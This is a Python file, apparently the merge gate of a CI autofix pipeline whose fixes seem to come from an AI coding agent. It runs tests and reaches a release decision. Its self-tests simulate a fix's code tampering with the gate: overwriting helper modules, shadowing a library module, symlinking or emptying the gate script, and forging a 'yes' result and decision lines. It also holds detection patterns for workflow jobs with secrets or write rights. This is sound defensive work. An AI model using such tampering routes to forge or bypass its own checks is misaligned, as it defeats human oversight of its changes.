SVAR = ('OK', 'FEIL', 'LES')


def uten_3d(names, own, klasse, d3):
    """(the tests the gate runs, the 3D tests it leaves to the week's regression) for a fix of this risk class (valg 4 A of
    docs/planer/actions-gjennomgang.md; Jonas 11.12.2026 with the question tool: out for lav, in for middels). Only for
    risiko.LAV, only the tests of the 3D list (d3: D3 in tests/run.py), and never a test the fix wrote or changed itself. Any
    other class, also one not known here: everything, as before."""
    if klasse != risiko.LAV: return list(names), []
    ute = [n for n in names if n in d3 and n not in own]
    return [n for n in names if n not in ute], ute


def dekk_igjen(files, cover, names):
    """names, with trip2 added when a changed file of src/ is left with none of its tests (S1 of the second check, 11.12.2026: a
    file whose only tests are 3D tests got no browser test at all for a lav fix, and not trip2 either, which only files outside
    the cover list got)."""
    bare = [f for f in files if f.startswith('src/') and f in cover and not any(t in names for t in cover[f])]
    return list(names) + (['trip2'] if bare and 'trip2' not in names else [])


def lagre(R, sha, base, base_ok=True, som=None):
    """What is kept of a decision's tests for the same commit (7b), or None when it is not whole: every test of the plan has an
    answer from the PR's build and the unit tests have run. Only results, never the decision (no why, risk, risiko or kontroll).
    base_ok False (the working branch moved while the tests ran): the answers from the working branch are left out."""
    t = R.get('tests') or {}
    if not (SHA.match(sha or '') and SHA.match(base or '')): return None
    if 'pr' not in t or not isinstance(t.get('unit'), bool) or any(n not in t['pr'] for n in t.get('names') or []): return None
    if any(w.startswith('bygget feiler') for w in R.get('why') or []): return None
    som = som if som is not None else kjort_som(t['names'])
    return {'v': LAGRET_V, 'sha': sha, 'base': base if base_ok else '', 'pr': {n: t['pr'][n] for n in t['names']}, 'som': som,
            'unit': [t['unit'], t.get('unit_linje') or ''], 'retry': {n: list(v) for n, v in (t.get('retry') or {}).items()},
            'base_res': dict(t.get('base') or {}) if base_ok else {}, 'unit_base': t.get('unit_base') if base_ok else None}


def les_lagret(d, sha, base, annen_base=None, som=None):
    """(L, why not) of kept results d for the PR's commit sha on the working branch's commit base. None unless d is what lagre
    writes, for exactly this commit, and for exactly this base; with annen_base (LAGRET_ANNEN_BASE) another base keeps the
    answers of the PR's own build and drops those from the working branch. L['samme_base'] says which. som(names) is kjort_som:
    a test that was run another way than the gate would run it now (or with another time factor) is left out, and so run again."""
    annen_base = LAGRET_ANNEN_BASE if annen_base is None else annen_base
    res = lambda x: isinstance(x, dict) and all(isinstance(k, str) and v in SVAR for k, v in x.items())
    try:
        if not isinstance(d, dict) or d.get('v') != LAGRET_V: return None, 'ikke et lagret resultat (versjon %r)' % (d.get('v') if isinstance(d, dict) else None)
        if not SHA.match(sha or '') or d.get('sha') != sha: return None, 'lagret for en annen commit'
        S = d.get('som')
        if not (isinstance(S, dict) and isinstance(S.get('tester'), dict) and isinstance(S.get('faktor'), str)): return None, 'det lagrede resultatet sier ikke hvordan testene ble kjørt'
        ok = (res(d.get('pr')) and res(d.get('base_res')) and isinstance(d.get('unit'), list) and len(d['unit']) == 2 and isinstance(d['unit'][0], bool)
              and isinstance(d['unit'][1], str) and d.get('unit_base') in (None, True, False) and isinstance(d.get('retry'), dict)
              and all(isinstance(k, str) and isinstance(v, list) and all(x in SVAR or x is None for x in v) for k, v in d['retry'].items()))
        if not ok: return None, 'det lagrede resultatet kan ikke leses'
    except Exception as e: return None, 'det lagrede resultatet kan ikke leses (%s)' % e
    same = bool(SHA.match(base or '')) and d.get('base') == base
    if not same and not annen_base: return None, 'lagret for en annen base (arbeidsgrenen har flyttet seg)'
    now = (som or kjort_som)(list(d['pr']))
    if now['faktor'] != S['faktor']: return None, 'lagret med en annen tidsfaktor'
    keep = {n for n in d['pr'] if S['tester'].get(n) == now['tester'].get(n)}
    return {'v': LAGRET_V, 'sha': sha, 'base': d.get('base'), 'samme_base': same, 'pr': {n: v for n, v in d['pr'].items() if n in keep}, 'unit': [d['unit'][0], d['unit'][1]],
            'retry': {n: list(v) for n, v in d['retry'].items() if n in keep}, 'base_res': dict(d['base_res']) if same else {}, 'unit_base': d['unit_base'] if same else None}, ''


def les_lagret_fil(path, sha, base):
    try: d = json.load(open(path, encoding='utf-8'))
    except (OSError, ValueError) as e: return None, 'ingen lagret fil (%s)' % str(e)[:80]
    return les_lagret(d, sha, base)


class _Trenger(Exception): pass


def uten_kjoring(n, own, known, retry):
    """Whether what igjen_one needs of red test n is all known already (known: the working branch's answer; retry: the kept runs
    again on the PR): then it needs no machine."""
    q = list(retry or [])
    def rp(ns):
        if not q: raise _Trenger()
        return {ns[0]: q.pop(0)}
    def rb(ns): raise _Trenger()
    try: igjen_one(n, own, known, rp, rb)
    except _Trenger: return False
    return True


def rode_maskiner(R, mine, base, errs, cost=None):
    """The tests red on the PR's build that get a machine of their own to be run again (the workflow's «igjen»), the cheapest
    first: none when the fix already has a fault (the decision tries none then), and not one whose answers are all kept from an
    earlier run of the same commit (7b)."""
    t = R['tests']; L = R.get('lagret') or {}
    if R['why'] or errs or (L and not L['unit'][0]): return []
    return [n for n in reds_of(R, mine, cost)
            if not uten_kjoring(n, n in t['own_names'], base.get(n), (L.get('retry') or {}).get(n))][:IGJEN_MAKS]


def mangler(R, L):
    """What of the plan's tests the kept results L do not answer: (the tests to run on the PR's build, whether the fix's own must
    run on the working branch's build). Without L: everything, as before."""
    t = R['tests']
    if not L: return list(t['names']), bool(t['own_names'] or t['unit_own'])
    return ([n for n in t['names'] if n not in L['pr']],
            any(n not in L['base_res'] for n in t['own_names']) or bool(t['unit_own'] and L['unit_base'] is None))


class Base:
    """The working branch's tree in a worktree, with the fix's own test files copied in, built once when first asked for. mut: the
    proof of a fix of a test (10): the fault it puts into the game there, before the build."""
    def __init__(self, base, own, mut=None):
        self.base, self.own, self.mut, self.dir, self.err = base, own, mut, None, ''

    def ready(self):
        if self.dir is None:
            self.dir = tempfile.mkdtemp(prefix='autofix-base-')
            git('worktree', 'add', '--detach', self.dir, self.base)
            # «rød test først» (18.11.2026): the fix's own test files are copied into the working branch's tree, so the gate sees them red there
            for f in self.own:
                os.makedirs(os.path.dirname(os.path.join(self.dir, f)), exist_ok=True)
                with open(os.path.join(REPO, f), 'rb') as src, open(os.path.join(self.dir, f), 'wb') as dst: dst.write(src.read())
            if self.mut:
                p = subprocess.run(['git', 'apply', '--whitespace=nowarn', os.path.join(REPO, self.mut)], cwd=self.dir, capture_output=True, text=True)
                if p.returncode: self.err = 'beviset lar seg ikke legge på: ' + p.stderr.strip()[-200:]
            self.err = self.err or build(self.dir)
        return not self.err

    def run(self, names):
        if not self.ready(): return {}
        names = [n for n in names if os.path.exists(os.path.join(self.dir, 'tests', n + '.py'))]
        if not self.mut: return run_tests(self.dir, names)[0]
        res = run_tests(self.dir, names + ['boottest'])[0]
        def logg(n):
            try: return open(os.path.join(self.dir, 'tests', 'out', 'logs', n + '.txt'), encoding='utf-8', errors='replace').read()
            except OSError: return ''
        return mutert(res, names, logg)

    def unit(self):
        return unit(self.dir)[0] if self.ready() else None

    def close(self):
        if not self.dir: return
        # the working branch's test logs beside the PR's, as base-<test>.txt (the workflow uploads tests/out/logs): a test red there must
        # be seen red for the right reason, not a crash (20.11.2026, the trial on #158)
        out = os.path.join(REPO, 'tests', 'out', 'logs')
        for f in glob.glob(os.path.join(self.dir, 'tests', 'out', 'logs', '*.txt')):
            try:
                os.makedirs(out, exist_ok=True)
                with open(f, 'rb') as src, open(os.path.join(out, 'base-' + os.path.basename(f)), 'wb') as dst: dst.write(src.read())
            except OSError: pass
        subprocess.run(['git', 'worktree', 'remove', '--force', self.dir], cwd=REPO, capture_output=True)


def mutert(res, names, logg):
    """The answers from the build with the proof's fault in it. Red counts only when a check of the test said so and the game still
    starts: a fault that stops the whole game makes any test red and proves nothing about what the test looks at."""
    if res.get('boottest') not in GREEN: return {}
    return {n: res[n] for n in names if n in res and (res[n] != 'FEIL' or SJEKK_ROD.search(logg(n)))}


def les_deler(R, d):
    """The parts' answers in the folder d: (the PR's tests, the working branch's, the unit tests there, the builds that failed,
    the red tests run again, the unit tests on the PR or None, the working branch's commits the parts ran on). The files are
    written on machines where the fix's own code has run, so they are read as what they are, claims about tests (steg 231):
    an answer that is not OK, FEIL or LES is no answer, and nothing else in a file is looked at. The file of the last job
    (--forbered, 'siste') goes over the others: it has every run again the decision asks for, in the decision's own order."""
    mine, base, ub, errs, pre, u, sh = {}, {}, None, [], {}, None, set()
    svar = lambda x: {vask(k, 80): v for k, v in x.items() if v in SVAR} if isinstance(x, dict) else {}
    # 7b: the kept results of the same commit first; what a machine has run now goes over them
    L = R.get('lagret') or {}
    mine.update(L.get('pr') or {}); base.update(L.get('base_res') or {}); ub = L.get('unit_base')
    X = []
    for f in sorted(glob.glob(os.path.join(d or '', '**', 'del-*.json'), recursive=True)) if d else []:
        try: x = json.load(open(f, encoding='utf-8'))
        except (OSError, ValueError): x = None
        if not isinstance(x, dict): errs.append('en del av testene skrev et svar som ikke kan leses (%s)' % os.path.basename(f)); continue
        X.append(x)
    for x in sorted(X, key=lambda x: x.get('siste') is True):
        if x.get('bygg'): errs.append(vask(x['bygg'], 300))
        mine.update(svar(x.get('pr'))); base.update(svar(x.get('base')))
        for n, v in (x.get('igjen') if isinstance(x.get('igjen'), dict) else {}).items():
            if isinstance(v, dict): pre[vask(n, 80)] = {'base': v.get('base') if v.get('base') in SVAR else None, 'retry': [r if r in SVAR else None for r in (v.get('retry') if isinstance(v.get('retry'), list) else [])][:RETRY]}
        if x.get('unit_base') in (True, False): ub = x['unit_base']
        if isinstance(x.get('unit'), list) and len(x['unit']) == 2 and isinstance(x['unit'][0], bool): u = (x['unit'][0], vask(x['unit'][1], 200))
        if isinstance(x.get('base_sha'), str): sh.add(x['base_sha'])
    return mine, base, ub, errs, pre, u, sh


def forbered(R, d, base_ref, alt=False):
    """Every run the decision needs that no machine has done yet, as one more part's file (steg 231): the unit tests on the PR,
    and a red test that got no machine of its own (more than IGJEN_MAKS, or its machine did not finish). alt: everything, one
    test after the other, as the one command does (the fix alone on main): the build, the tests, the fix's own on the base.
    Runs the fix's code, so it decides nothing: the decision is taken afterwards, where none of that code runs (avgjor_rent),
    from what is written here. The runs are found by letting decide() ask for them and writing down each answer."""
    out = {'siste': True, 'pr': {}, 'base': {}, 'igjen': {}}
    if R['why']: return out
    t = R['tests']; mine, base, ub, errs, pre, u, sh = les_deler(R, d)
    B = Base(base_ref, t['own'], t.get('mutasjon')); built = {'pr': False, 'err': ''}; rec = out['igjen']
    def bygg():
        if not built['pr']: built['pr'] = True; built['err'] = build(REPO)
        if built['err']: out['bygg'] = built['err']
        return not built['err']
    q = {n: list(v.get('retry') or []) for n, v in pre.items()}
    def run_pr(ns):
        if all(q.get(n) for n in ns): r = {n: q[n].pop(0) for n in ns}
        else: r = run_tests(REPO, ns)[0] if bygg() else {}
        for n in ns: rec.setdefault(n, {'base': None, 'retry': []})['retry'].append(r.get(n))
        return r
    def run_base(ns):
        if all(n in pre and pre[n].get('base') is not None for n in ns): r = {n: pre[n]['base'] for n in ns}
        else: r = B.run(ns)
        for n in ns: rec.setdefault(n, {'base': None, 'retry': []})['base'] = r.get(n)
        return r
    try:
        if alt:
            if bygg():
                out['pr'] = run_tests(REPO, [n for n in t['names'] if n not in mine])[0]; mine.update(out['pr'])
            out['base'] = B.run([n for n in t['own_names'] if n not in base]); base.update(out['base'])
            if t['unit_own'] and ub is None: ub = B.unit(); out['unit_base'] = ub
            if B.err: out['bygg_base'] = B.err
        if errs or out.get('bygg'): R['why'].append('bygget feiler')
        u = unit(REPO); out['unit'] = [u[0], u[1]]
        decide(R, mine, base, run_pr, run_base, u, ub, cost_fn())
    finally: B.close()
    return out


def avgjor_rent(R, d):
    """The decision from the parts' answers alone (steg 231): nothing is built and no test runs here, so this is taken in a job
    where no code of the fix runs. R is this job's own check() of the fix, not the plan another job wrote. A run the decision
    asks for that no part has, is no answer, and that is a fault: the fix is stopped, never waved through."""
    mine, base, ub, errs, pre, u, sh = les_deler(R, d)
    if errs: R['why'].append('bygget feiler: ' + errs[0])
    q = {n: list(v.get('retry') or []) for n, v in pre.items()}; uten = []
    def run_pr(ns):
        if all(q.get(n) for n in ns): return {n: q[n].pop(0) for n in ns}
        uten.extend(n for n in ns if n not in uten); return {}
    def run_base(ns):
        return {n: pre[n]['base'] for n in ns if n in pre and pre[n].get('base') is not None}
    if u is None: u = (False, 'ingen del har svaret fra enhetstestene (jobben som kjører dem, ble ikke ferdig)')
    decide(R, mine, base, run_pr, run_base, u, ub, cost_fn())
    R['tests']['igjen'] = pre
    if uten: R['why'].append('ikke kjørt igjen av noen maskin, så de har ikke noe svar: ' + ', '.join(uten))
    return R


IGJEN_MAKS = 6   # at most this many red tests are run again on machines of their own (the workflow's «igjen»); the rest, in the decision


def igjen_one(n, own, known, run_pr, run_base):
    """What the gate needs to know of a test red on the PR: {'base': the working branch's answer, 'retry': the runs again on the PR}.
    An old test is run on the working branch first (known: its answer there, if any), and red there too is the end of it: not the fix's
    doing. Else, and for the fix's own test, it is run again alone on the PR, up to RETRY times, until it is green once. The same for the
    one command, the decision and a machine of its own in the workflow (20.11.2026: three red 3D tests one after the other took the
    decision 93 minutes on #159; now each has a machine)."""
    d = {'base': known, 'retry': []}
    if not own:
        if d['base'] is None: d['base'] = run_base([n]).get(n)
        if d['base'] == 'FEIL': return d
    for _ in range(RETRY):
        r = run_pr([n]).get(n); d['retry'].append(r)
        if r in GREEN: break
    return d


def reds_of(R, mine, cost=None):
    """The tests red on the PR's build, the cheapest first (decide tries them in this order)."""
    names = R['tests']['names']; cost = cost or (lambda n: 0)
    return sorted((n for n in names if mine.get(n) == 'FEIL'), key=lambda n: (cost(n), names.index(n)))


def decide(R, mine, base, run_pr, run_base, unit_ok, unit_base=None, cost=None):
    """4 and 5 on the results. mine: the PR's build, {test: OK|FEIL|LES}; base: what is known of the working branch's (the fix's own
    tests); run_pr(names) and run_base(names) run more and return the same; unit_ok: (green, last line) of the unit tests on the PR;
    unit_base: the unit tests on the working branch with the fix's own copied in (None when not run); cost(name): seconds expected.
    Fills R['tests'] and R['why'] / R['risk']."""
    t = R['tests']; names, own = t['names'], set(t['own_names']); base = dict(base); cost = cost or (lambda n: 0)
    t['pr'] = dict(mine); t['unit'] = unit_ok[0]; t['unit_linje'] = unit_ok[1]; t['retry'] = {}; t['rod_fra_for'] = []; t['ikke_sjekket'] = []
    if not unit_ok[0]: R['why'].append('enhetstestene er røde: ' + unit_ok[1])
    for n in names:
        if n not in mine: R['why'].append('testen %s ga ikke noe svar' % n)
    reds = reds_of(R, mine, cost)
    for i, n in enumerate(reds):
        if R['why']:   # one fault is enough: the rest are not tried (20.11.2026)
            t['ikke_sjekket'] = reds[i:]; break
        d = igjen_one(n, n in own, base.get(n), run_pr, run_base)
        if d['base'] is not None: base[n] = d['base']
        # an old test red on the working branch too is not the fix's doing
        if n not in own and d['base'] == 'FEIL': t['rod_fra_for'].append(n); continue
        again = d['retry']
        t['retry'][n] = again
        if again and again[-1] in GREEN: t.setdefault('flaky', []).append(n); continue
        if n in own: R['why'].append('testen %s som rettingen skrev, er rød med rettingen, også %d ganger til alene' % (n, len(again)))
        else: R['why'].append('testen %s er rød med rettingen%s, også %d ganger til alene' % (n, ', grønn uten' if n in base else '', len(again)))
    t['base'] = base
    if unit_base is not None: t['unit_base'] = unit_base
    # the proof: the fix's own test red without it and green with it (CLAUDE.md «Se testen feile før den stoles på»). Only a pure CSS or
    # text change is let through without one (risiko.css_tekst; Jonas 18.11.2026: «rene CSS- og tekstjusteringer skal kunne
    # verifiseres med bygg og visuell sjekk»). Without it a lav fix does not go out by itself: it waits for Jonas
    proof = [n for n in names if n in own and base.get(n) == 'FEIL' and mine.get(n) in GREEN]
    if t.get('unit_own') and unit_ok[0] and unit_base is False: proof.append('unit')
    t['bevis'] = proof
    if not R['why'] and not proof and not R['risiko'].get('css_tekst'):
        R['risk'].append('testen er ikke rød i en egen sjekk når feilen i beviset er lagt inn, så ingenting viser at den fortsatt fanger noe' if t.get('mutasjon') else 'ingen test rettingen skrev, er rød uten rettingen og grønn med den («rød test først»; bare ren CSS og tekst slipper)')


def finish(R, out, no_tests=False):
    print = skriv   # (every line of the answer is washed: the reasons carry text from the parts' files and file names of the fix)
    R['ok'] = not R['why'] and not R['risk']
    R['klar'] = not R['why'] and bool(R['risk'])        # ready for Jonas' click: no fault, only the risk
    # the proof that this is a finished decision (bevis): the commit under test, the run, and the answer, in the file. The file is
    # written first and whole (skriv_json), before a line is printed: the workflow takes the answer from it (--les), never from
    # the printout and never from the exit code
    kode = 0 if R['ok'] else 3 if R['klar'] else 1
    try: sha = git('rev-parse', 'HEAD').strip()
    except (subprocess.CalledProcessError, OSError): sha = ''
    R['avgjort'] = {'sha': sha, 'kjoring': os.environ.get('GITHUB_RUN_ID') or '', 'kode': kode}
    if out: skriv_json(R, out)
    if R['ok'] and R.get('testretting'): print('SLIPPES UT: en rettet test, med beviset og ja fra begge kontrollene etter siste commit; spillet er ikke endret')
    elif R['ok'] and R['risiko']['klasse'] == risiko.MIDDELS: print('SLIPPES UT: middels risiko innenfor budsjettet, med ja fra kontrollen etter siste commit; filene, koden og testene holder')
    elif R['ok']: print('SLIPPES UT: risikoen, filene, størrelsen, koden og testene holder')
    elif R['klar']: print('KLAR, VENTER PÅ JONAS: %s (%s)' % ('; '.join(R['risk']), 'testene ikke kjørt' if no_tests else 'filene, koden og testene holder'))
    else: print('STOPPET: ' + '; '.join(R['why'] + R['risk']))
    print('risiko: %s' % R['risiko']['klasse'])
    if R.get('testretting'): print('testretting: ' + R['testretting']['test'])   # (autofix.yml «køen» reads this line: merged, never released)
    for m in R.get('merk') or []: print('merk: ' + m)
    t = R['tests']
    # (here, so it is within what the workflow's comment shows of a fix that is stopped or waits; and last, below, for a merged one)
    d3 = '3D-tester ikke kjørt i porten (lav risiko; de står i ukesrunden, Jonas 11.12.2026): ' + ', '.join(t.get('d3_ute') or [])
    if t.get('d3_ute') and not R['ok']: print(d3)
    for l in R['bad'][:20]: print('  ' + l)
    if t.get('flaky'): print('ustabile (røde én gang, grønne alene etterpå):', ', '.join(t['flaky']))
    if t.get('rod_fra_for'): print('røde også uten rettingen (ikke rettingens feil):', ', '.join(t['rod_fra_for']))
    if R.get('gjenbrukt'): print('gjenbrukt fra en tidligere kjøring av samme commit:', R['gjenbrukt'])
    if t.get('ikke_sjekket'): print('ikke prøvd igjen etter den første feilen:', ', '.join(t['ikke_sjekket']))
    if 'pr' in t: print('tester:', json.dumps({n: [t['pr'].get(n), t.get('base', {}).get(n)] for n in t['names']}, ensure_ascii=False))
    if t.get('bevis'): print('bevis (rød uten rettingen, grønn med):', ', '.join(t['bevis']))
    # (last, so it is in the three lines the workflow's comment on a merged fix shows)
    if t.get('d3_ute') and R['ok']: print(d3)
    print(avgjort_linje(sha, R['avgjort']['kjoring'], kode))   # (for the reader; the workflow takes the answer from the file, --les)
    sys.stdout.flush(); sys.exit(kode)


def cost_fn():
    tt = deler.tider()
    return lambda n: deler.tid(n, tt)


def _kuttet(*a, **k): raise AssertionError('avgjørelsen prøvde å bygge eller kjøre noe')


def _to_jobber(names, own, mine, base_known, pr_again, base_more, unit_ok, unit_base, unit_own, css, alt):
    """(why, risk, bevis) of a made-up fix taken through forbered() and then avgjor_rent(), for the selftest."""
    R0 = lambda: {'why': [], 'risk': [], 'risiko': {'klasse': risiko.LAV, 'css_tekst': css},
                  'tests': {'names': list(names), 'own_names': list(own), 'own': ['tests/%s.py' % x for x in own], 'unit_own': unit_own}}
    d = tempfile.mkdtemp(prefix='gate-jobber-'); pa = {k: list(v) for k, v in pr_again.items()}; forst = {'pr': alt, 'base': alt}
    def skriv(navn, x): json.dump(x, open(os.path.join(d, navn), 'w', encoding='utf-8'))
    if not alt:
        skriv('del-pr-1.json', {'pr': mine}); skriv('del-base.json', dict({'base': base_known}, **({'unit_base': unit_base} if unit_base is not None else {})))
    def f_tests(root, ns, env=None):
        if forst['pr']: forst['pr'] = False; return {x: mine[x] for x in ns if x in mine}, ''
        return {x: (pa[x].pop(0) if pa.get(x) else 'FEIL') for x in ns}, ''
    class F_Base:
        def __init__(self, base, own, mut=None): self.err = ''
        def run(self, ns):
            if forst['base']: forst['base'] = False; return {x: base_known[x] for x in ns if x in base_known}
            return {x: base_more.get(x, 'OK') for x in ns}
        def unit(self): return unit_base
        def close(self): pass
    G = globals(); real = {k: G[k] for k in ('run_tests', 'Base', 'unit', 'build', 'cost_fn')}
    try:
        G.update(run_tests=f_tests, Base=F_Base, unit=lambda root: unit_ok, build=lambda root: '', cost_fn=lambda: (lambda x: {'tung': 1500}.get(x, 10)))
        skriv('del-siste.json', forbered(R0(), None if alt else d, 'x', alt))
        G.update(run_tests=_kuttet, Base=_kuttet, unit=_kuttet, build=_kuttet)
        R = avgjor_rent(R0(), d)
    finally:
        G.update(real); shutil.rmtree(d, ignore_errors=True)
    return R['why'], R['risk'], R['tests']['bevis']


def _gift(kilde):
    """What of the gate's own a fix's code could swap after the gate has started (steg 231), tried on a copy of the gate's files
    (kilde: the tree to copy them from): the copy is loaded as the workflow loads it (the script's own folder first on the import
    path), then its helpers are overwritten and a module with a standard library's name is laid beside them, and the gate is
    asked to use them. Returns what was taken from the swapped files (empty when nothing was)."""
    d = tempfile.mkdtemp(prefix='gate-gift-')
    try:
        for f in ('tools/autofix/gate.py', 'tools/autofix/codexdom.py', 'tools/ci/risiko.py', 'tools/ci/faqsjekk.py', 'tools/regresjon/deler.py', 'tests/run.py'):
            os.makedirs(os.path.dirname(os.path.join(d, f)), exist_ok=True); shutil.copy(os.path.join(kilde, f), os.path.join(d, f))
        for f in glob.glob(os.path.join(kilde, 'tools', 'regresjon', '*.json')) + glob.glob(os.path.join(kilde, 'tools', 'ci', '*.json')) + glob.glob(os.path.join(kilde, 'tools', 'ci', '*.py')):
            shutil.copy(f, os.path.join(d, os.path.relpath(f, kilde)))
        barn = r"""
import os, sys
d = sys.argv[1]; sys.argv = ['gate.py']; sys.path.insert(0, os.path.join(d, 'tools', 'autofix'))
import gate
gift = "raise SystemExit('GIFT ' + __name__)" + chr(10)
for f in ('tools/regresjon/deler.py', 'tests/run.py', 'tests/colorsys.py', 'tools/autofix/colorsys.py', 'tools/ci/colorsys.py', 'tools/regresjon/colorsys.py'):
    open(os.path.join(d, f), 'w').write(gift)
for m in ('deler', 'run'): sys.modules.pop(m, None)   # (as when they had not been loaded yet: before steg 231 they were imported inside the functions)
tatt = []
for navn, f in (('cost_fn', lambda: gate.cost_fn()('trip2')), ('unlisted', lambda: gate.unlisted(['trip2', 'finnes_ikke'])),
                ('split', lambda: gate.split({'tests': {'names': ['trip2'], 'own_names': [], 'unit_own': False}})),
                ('et bibliotek hentet senere', lambda: __import__('colorsys'))):
    try: f()
    except SystemExit as e: tatt.append('%s (%s)' % (navn, e))
print('TATT:' + '; '.join(tatt))
"""
        p = subprocess.run([sys.executable, '-c', barn, d], capture_output=True, text=True, cwd=d)
        m = re.search(r'^TATT:(.*)$', p.stdout, re.M)
        return m.group(1) if m else 'prøven kunne ikke kjøres: ' + (p.stderr or p.stdout)[-300:]
    finally: shutil.rmtree(d, ignore_errors=True)


def wf_jobber(wf):
    """{job: its text} of a workflow's text, the lines that are comments from their start taken out (a comment may name anything)."""
    out, navn = {}, None
    for l in wf.split('\njobs:\n', 1)[1].split('\n'):
        m = re.match(r'^  ([A-Za-z_][\w-]*):\s*$', l)
        if m: navn = m.group(1); out[navn] = ''
        elif navn and not l.strip().startswith('#'): out[navn] += l + '\n'
    return out


# what in a job's text runs code of the tree under test (the fix's build and tests), and what gives a job something to lose
WF_KODE = [(re.compile(r'gate\.py(?![^\n]*--(?:lag-plan|rode|rent|sjekk-kontroll|oppfrisk-kontroll|bevis|les|selftest)\b)'), 'porten i en modus som bygger og kjører tester'),
           (re.compile(r'(?<![\w-])node\s+(?!--version)\S'), 'node'), (re.compile(r'build\.mjs'), 'bygget'), (re.compile(r'tests/run\.py|tests/unit/'), 'testene'),
           (re.compile(r'python3?\s+(?!(?:\.\./)?porten/|-c\b|-I\s+-c\b|-m\s+playwright\b|-m\s+pip\b)\S+'), 'et skript fra treet som prøves'), (re.compile(r'\bnpm\b|\bnpx\b|\bmake\b'), 'npm eller make'),
           (re.compile(r'(?<![\w/.-])(?:bash|sh)\s+(?!-c\b|-e\b)[\w./-]+|^\s+\./[\w./-]+', re.M), 'et skallskript fra treet som prøves')]
WF_SKRIV = [(re.compile(r'(?m)^\s+[a-z-]+:\s*write\b'), 'en rettighet til å skrive'), (re.compile(r'secrets\.'), 'en hemmelighet'),
            (re.compile(r'id-token'), 'et id-token')]


def wf_steg(wf, navn):
    """The script of the step `navn` in a workflow's text (its run: | block), with the workflow's own expressions made plain text."""
    L = wf.split('\n'); i = next(n for n, l in enumerate(L) if l.strip() in ('- name: ' + navn, "- name: '%s'" % navn))
    j = next(n for n in range(i, len(L)) if L[n].strip() == 'run: |'); ind = len(L[j]) - len(L[j].lstrip()) + 2
    out = []
    for l in L[j + 1:]:
        if l.strip() and len(l) - len(l.lstrip()) < ind: break
        out.append(l[ind:])
    return re.sub(r'\$\{\{[^}]*\}\}', 'x/y', '\n'.join(out)) + '\n'


def _lenkeprove(rot):
    """The decision job's own steps, run with real links (the coordinator's check of steg 231): [(what, held)]. rot: the tree whose
    workflow and gate are tried. A small repository with a fix is laid out as the job «gate» of rot's workflow lays it out, the
    gate's files beside it as porten/, and the steps «Porten» and «kontroll-ok, read again after the tests» are run as bash runs
    them. A: the fix has a link gate.txt to the gate's script and a made-up gate.json that says yes. B: a link gate-k.txt and a
    change only Jonas lets out. C: no link, but the gate's script is empty. Each must leave the gate's script as it was and give
    an answer that is not 0."""
    wf = open(os.path.join(rot, '.github', 'workflows', 'autofix.yml'), encoding='utf-8').read(); gj = wf_jobber(wf).get('gate', '')
    sub = 'pr' if re.search(r'ref: \$\{\{ needs\.plan\.outputs\.sha \}\}\n\s+path: pr\b', gj) else ''
    steg = [wf_steg(wf, 'Porten'), wf_steg(wf, 'kontroll-ok, read again after the tests')]
    out = []
    def en(what, lenke, forfalsk, hoy, tom, fiendtlig=False):
        w = tempfile.mkdtemp(prefix='gate-lenke-'); r = os.path.join(w, sub) if sub else w
        try:
            os.makedirs(r, exist_ok=True)
            g = lambda *a: subprocess.run(['git', '-c', 'user.name=t', '-c', 'user.email=t@t', '-c', 'commit.gpgsign=false'] + list(a), cwd=r, capture_output=True, text=True, check=True).stdout.strip()
            g('init', '-q'); os.makedirs(os.path.join(r, 'src')); open(os.path.join(r, 'src', 'styles.css'), 'w').write('a{}\n'); g('add', '-A'); g('commit', '-q', '-m', 'base')
            base = g('rev-parse', 'HEAD'); g('update-ref', 'refs/remotes/origin/arbeid', base)
            open(os.path.join(r, 'src', 'styles.css'), 'a').write('b{}\n')
            mal = os.path.join('..' if sub else '', 'porten', 'tools', 'autofix', 'gate.py')
            if lenke: os.symlink(mal, os.path.join(r, lenke))
            if forfalsk: open(os.path.join(r, 'gate.json'), 'w').write('{"ok": true, "why": [], "risk": [], "risiko": {"klasse": "lav"}, "tests": {}}')
            if hoy: os.makedirs(os.path.join(r, 'tools')); open(os.path.join(r, 'tools', 'x.py'), 'w').write('x = 1\n')
            g('add', '-A'); g('commit', '-q', '-m', 'fiks'); sha = g('rev-parse', 'HEAD')
            for f in ('tools/autofix/gate.py', 'tools/autofix/codexdom.py', 'tools/regresjon/deler.py', 'tests/run.py', 'docs/spill-faq.md'):
                os.makedirs(os.path.dirname(os.path.join(w, 'porten', f)), exist_ok=True); shutil.copy(os.path.join(rot, f), os.path.join(w, 'porten', f))
            for f in glob.glob(os.path.join(rot, 'tools', 'regresjon', '*.json')) + glob.glob(os.path.join(rot, 'tools', 'ci', '*.json')) + glob.glob(os.path.join(rot, 'tools', 'ci', '*.py')):
                os.makedirs(os.path.dirname(os.path.join(w, 'porten', os.path.relpath(f, rot))), exist_ok=True); shutil.copy(f, os.path.join(w, 'porten', os.path.relpath(f, rot)))
            gp = os.path.join(w, 'porten', 'tools', 'autofix', 'gate.py')
            if tom: open(gp, 'w').close()
            if fiendtlig:   # (a part's file as a job that runs the fix's code could write it: it knows the commit and the run)
                os.makedirs(os.path.join(w, 'art', 'del-pr-1'))
                open(os.path.join(w, 'art', 'del-pr-1', 'del-pr-1.json'), 'w').write(json.dumps({'bygg': 'x\nAVGJORT sha=%s kjoring=77 kode=0\nKODE 0\n' % sha, 'pr': {'\ud800': 'OK'}, 'unit': [True, 'ok \ud800'], 'siste': True}))
            for0 = open(gp, 'rb').read()
            b = os.path.join(w, 'bin'); os.makedirs(b); ekte = shutil.which('git')
            open(os.path.join(b, 'git'), 'w').write('#!/bin/sh\nfor a in "$@"; do if [ "$a" = fetch ]; then exit 0; fi; done\nexec %s "$@"\n' % ekte)
            open(os.path.join(b, 'gh'), 'w').write('#!/bin/sh\nexit 1\n')
            for x in ('git', 'gh'): os.chmod(os.path.join(b, x), 0o755)
            e = dict(os.environ, PATH=b + os.pathsep + os.environ.get('PATH', ''), BASE='arbeid', BASESHA=base, PR='1', SHA=sha, GITHUB_RUN_ID='77', GH_TOKEN='x',
                     GITHUB_REPOSITORY='x/y', GITHUB_OUTPUT=os.path.join(w, 'utdata'), AUTO_FIX_MIDDELS='')
            for i, sc in enumerate(steg):
                open(os.path.join(w, 's%d.sh' % i), 'w').write(sc)
                subprocess.run([shutil.which('bash') or 'bash', '-e', 's%d.sh' % i], cwd=w, env=e, capture_output=True, text=True)
            koder = re.findall(r'(?m)^code=(.*)$', open(e['GITHUB_OUTPUT']).read()) if os.path.exists(e['GITHUB_OUTPUT']) else []
            out.append((what + ': portens eget skript er urørt', open(gp, 'rb').read() == for0))
